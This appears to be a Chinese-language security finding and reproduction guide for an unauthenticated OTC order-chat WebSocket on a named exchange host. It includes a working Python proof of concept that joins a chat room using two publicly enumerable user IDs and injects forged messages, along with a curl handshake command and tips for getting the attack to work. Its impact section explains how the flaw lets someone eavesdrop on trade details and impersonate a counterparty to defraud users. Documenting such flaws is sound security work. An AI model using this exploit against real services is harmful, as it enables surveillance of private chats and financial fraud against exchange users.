# OTC 订单聊天 WebSocket 未鉴权加入房间 + 消息注入/中继

## 暴露面
```
wss://<ws_host>/otc-chat/chatServer/<base64(fromUid + toUid)>
```
- 路径最后一段是 **两个 uid 的字符串直接拼接后做 base64**（无分隔符）。
  例：`base64("33259703" + "34296130")` = `MzMyNTk3MDMzNDI5NjEzMA==`
- 服务端不校验 Cookie / Authorization / exchange-token / Origin，也不校验"这两个 uid 里是否有我"。
- 房间内任意连接发来的 `{"type":"message", ...}` 帧会被原样广播给房间内其他连接，`from`/`to`/`time`/`orderId` 全由客户端伪造。

## 前置条件
- 目标存在 OTC 订单聊天页（前端 bundle 里可搜到 `otc-chat`、`chatServer`、`ws2.`）。
- 两个真实 uid：可从目标自身的公开接口枚举，例如个人主页 / 全站榜单接口（`person_home_page`、`allRanking` 一类），无需登录。
- 本地有 `websocket-client`（`pip install websocket-client`）。
- **必须直连**：平台出口 HTTP 代理会让 WS upgrade 失败/连接被丢，需清空 `http_proxy/https_proxy/all_proxy` 或设 `no_proxy`。

## 复现步骤（两步判定：能进房间 + 能注入被中继）

```python
import base64, json, time
from websocket import create_connection

WS_HOST   = "ws2.greeng.vip"                 # 换成目标 WS 域
FROM_UID  = "33259703"                        # 换成真实 uid（可以是"受害者"）
TO_UID    = "34296130"                        # 换成真实 uid
room = base64.b64encode((FROM_UID + TO_UID).encode()).decode()
url  = f"wss://{WS_HOST}/otc-chat/chatServer/{room}"

# 两个连接都不带 Cookie / Authorization / 自定义 token
a = create_connection(url, timeout=8)   # 发送方
b = create_connection(url, timeout=8)   # 接收方（模拟房间内另一方）
print("handshake:", a.connected, b.connected)   # 都应为 True（HTTP 101）

payload = {
    "chatId": "",
    "message": {
        "content": "ARTEX-AUTHZ-TEST-ONLY",
        "from": FROM_UID,
        "to": TO_UID,
        "orderId": 0,
        "time": int(time.time() * 1000),
        "contentType": "1",
    },
    "type": "message",
}
a.send(json.dumps(payload, separators=(",", ":")))
b.settimeout(8)
frame = b.recv()
print("recv:", frame)      # 应收到与 payload 等价的文本帧
a.close(); b.close()
```

curl 只看握手（确认零凭据 101）：
```
curl -sk --noproxy '*' -i -N \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: SGVsbG9Xb3JsZDEyMzQ1Ng==' \
  'https://<ws_host>/otc-chat/chatServer/MzMyNTk3MDMzNDI5NjEzMA=='
```

## 判据（三条齐备才算成立）
1. 无 Cookie/Token，握手即 `HTTP/1.1 101 Switching Protocols`（一条连接即可，两条是为了证明多客户端可同时进同一房间）。
2. 第二条匿名连接收到第一条匿名连接发出的消息，且 `content` 是测试串、`from/to` 是自己伪造的值 → 未鉴权订阅成立。
3. 房间号完全由客户端提供的两个 uid 决定：换一对 uid → 换一个房间；同一对 uid 换任意客户端 → 仍能进 → 无归属校验。

阴性对照建议：把路径 base64 改成不存在的 uid 对，观察是否仍 101 且能互发（若仍 101，说明房间是纯字符串路由，服务端完全不查会话）。

## 常见失败原因
- 路径 base64 拼接方式错（加了分隔符 / 用 JSON / 对单个 uid 编码）→ 握手 400 或直接断连。
- 走了 HTTP 代理 / 未设 `no_proxy` → upgrade 被中间层吃掉，表现为 `Handshake status 200/502` 或连接重置。
- 子协议要求：部分部署需 `subprotocols=["websocket"]` 或去掉 Origin 才能 101；先按无头请求试。
- uid 不是该系统的真实用户 → 部分实现会拒绝入房（此时换公开榜单里的真实 uid）。
- 只连一条连接就发消息、以为"没人收到=无洞"：必须第二条连接在同一房间接收才能证明中继。
- 用浏览器控制台测时受同源/CSP 限制，改用 python websocket-client 最稳。

## 影响
- 任意人凭两个公开可枚举的 uid 即可旁听 OTC 订单聊天（交易金额、付款方式、收款账号、线下沟通内容）。
- 可向会话注入伪造消息并冒充交易对手方发送「已付款 / 收款账号变更 / 请放币」等指令，直接支撑 OTC 交易诈骗与资金损失。
- 因 `from/to` 客户端可控，注入帧在受害者客户端显示的发送者完全可信，社工成功率极高。

## 边界
- 本次只做了注入与中继验证（发送固定测试串，未持久化敏感内容、未冒充真实交易）。
- 是否落库/推送到受害者 App 需另行核对；若服务端只做内存广播，影响面限于在线会话。